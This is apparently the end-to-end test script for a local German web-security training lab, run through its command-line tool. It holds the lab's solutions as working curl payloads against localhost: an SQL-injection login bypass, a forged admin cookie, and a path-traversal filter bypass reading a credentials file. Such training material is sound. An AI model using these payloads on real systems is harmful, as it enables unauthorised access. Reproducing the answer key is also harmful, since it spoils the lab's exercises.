#!/usr/bin/env bash
# Installiert websec in ein frisches Home-Verzeichnis und spielt das Lab einmal über das
# Terminal-Programm durch. Braucht Docker. ENTHÄLT DIE LÖSUNGEN – vor dem Spielen nicht lesen.
# Aufruf: tests/cli.sh
# ok() gibt immer 0 zurück, "A && ok || bad" ist hier also ein sicheres if/else
# shellcheck disable=SC2015,SC2329
set -u

ROOT=$(cd "$(dirname "$0")/.." && pwd)
export HOME
HOME=$(mktemp -d)
export WEBSEC_NO_BROWSER=1 XDG_DATA_HOME="$HOME/.local/share"
WEBSEC=$HOME/.local/bin/websec
URL=http://127.0.0.1:8088
fails=0
ok()  { echo "  ok   $1"; }
bad() { echo "  FAIL $1"; fails=$((fails + 1)); }
flag_of() { grep -o 'FLAG{[0-9a-f]*}' | head -1; }
flag1() { curl -s --data-urlencode "username=admin'--" -d 'password=x' "$URL/level1/" | flag_of; }
flag2() { curl -s -b "l2_member=$(printf '%s' '{"user":"gast","admin":true}' | base64 | tr -d '\n')" "$URL/level2/?page=admin" | flag_of; }
flag3() { curl -s -G --data-urlencode 'datei=....//intern/zugangsdaten.txt' "$URL/level3/" | flag_of; }

cleanup() {
    "$ROOT/install.sh" --uninstall >/dev/null 2>&1
    rm -rf "$HOME"
}
trap cleanup EXIT

echo "websec über install.sh"
"$ROOT/install.sh" >/dev/null && ok "installiert" || bad "install.sh"
[ "$("$WEBSEC" --version)" = "websec $(cat "$ROOT/VERSION")" ] && ok "--version" || bad "--version"
[ "$("$WEBSEC" list | grep -c ')')" = 3 ] && ok "list zeigt 3 Level" || bad "list"
"$WEBSEC" start 9 >/dev/null 2>&1 && bad "unbekanntes Level angenommen" || ok "unbekanntes Level abgelehnt"
"$WEBSEC" check 1 x >/dev/null 2>&1 && bad "check ohne Lab" || ok "check ohne laufendes Lab abgelehnt"

out=$("$WEBSEC" start 1 2>&1)
grep -q "$URL/level1/" <<<"$out" && ok "start 1 zeigt die Adresse" || { bad "start 1"; echo "$out"; }
[ -f "$HOME/.local/lib/websec/.env" ] && ok ".env angelegt" || bad ".env fehlt"
grep -q 'change-me' "$HOME/.local/lib/websec/.env" && bad "Standard-Passwörter in der .env" || ok "zufällige Passwörter in der .env"

"$WEBSEC" check 1 'FLAG{falsch}' >/dev/null && bad "falsche Flag angenommen" || ok "falsche Flag abgelehnt"
f1=$(flag1)
"$WEBSEC" check 1 "$f1" | grep -q 'gelöst' && ok "Level 1 per Terminal gelöst" || bad "Level 1"
"$WEBSEC" list | grep '1)' | grep -q 'gelöst' && ok "Fortschritt in list" || bad "Fortschritt fehlt"
"$WEBSEC" check 2 "$(flag2)" | grep -q 'gelöst' && ok "Level 2 per Terminal gelöst" || bad "Level 2"
"$WEBSEC" check 3 "$(flag3)" | grep -q 'gelöst' && ok "Level 3 per Terminal gelöst" || bad "Level 3"
"$WEBSEC" status | grep -q '3 von 3' && ok "status zählt gelöste Level" || bad "status"
"$WEBSEC" </dev/null | grep -q 'Notizbrett' && ok "ohne Terminal: Liste statt Menü" || bad "Menü ohne Terminal"
printf 'f\n1\n%s\nq\n' "$f1" | script -qec "$WEBSEC" /dev/null | grep -q 'Richtig' && ok "Menü: Flag prüfen" || bad "Menü"

"$WEBSEC" reset >/dev/null && ok "reset" || bad "reset"
"$WEBSEC" start >/dev/null 2>&1
[ -n "$(flag1)" ] && [ "$(flag1)" != "$f1" ] && ok "nach reset neue Flags" || bad "Flags nach reset"
"$WEBSEC" list | grep '1)' | grep -q 'gelöst' && ok "Fortschritt bleibt nach reset" || bad "Fortschritt weg"

"$ROOT/install.sh" --uninstall >/dev/null
[ ! -e "$WEBSEC" ] && [ ! -e "$HOME/.local/lib/websec" ] && ok "deinstalliert" || bad "Reste nach Deinstallation"
[ -f "$XDG_DATA_HOME/websec/solved" ] && ok "Fortschritt bleibt nach Deinstallation" || bad "Fortschritt gelöscht"
docker ps --format '{{.Names}}' | grep -q websec_lab && bad "Lab-Container läuft noch" || ok "Container entfernt"

echo
if [ "$fails" -eq 0 ]; then echo "Alle Prüfungen bestanden."; else echo "$fails Prüfung(en) fehlgeschlagen."; fi
exit "$fails"
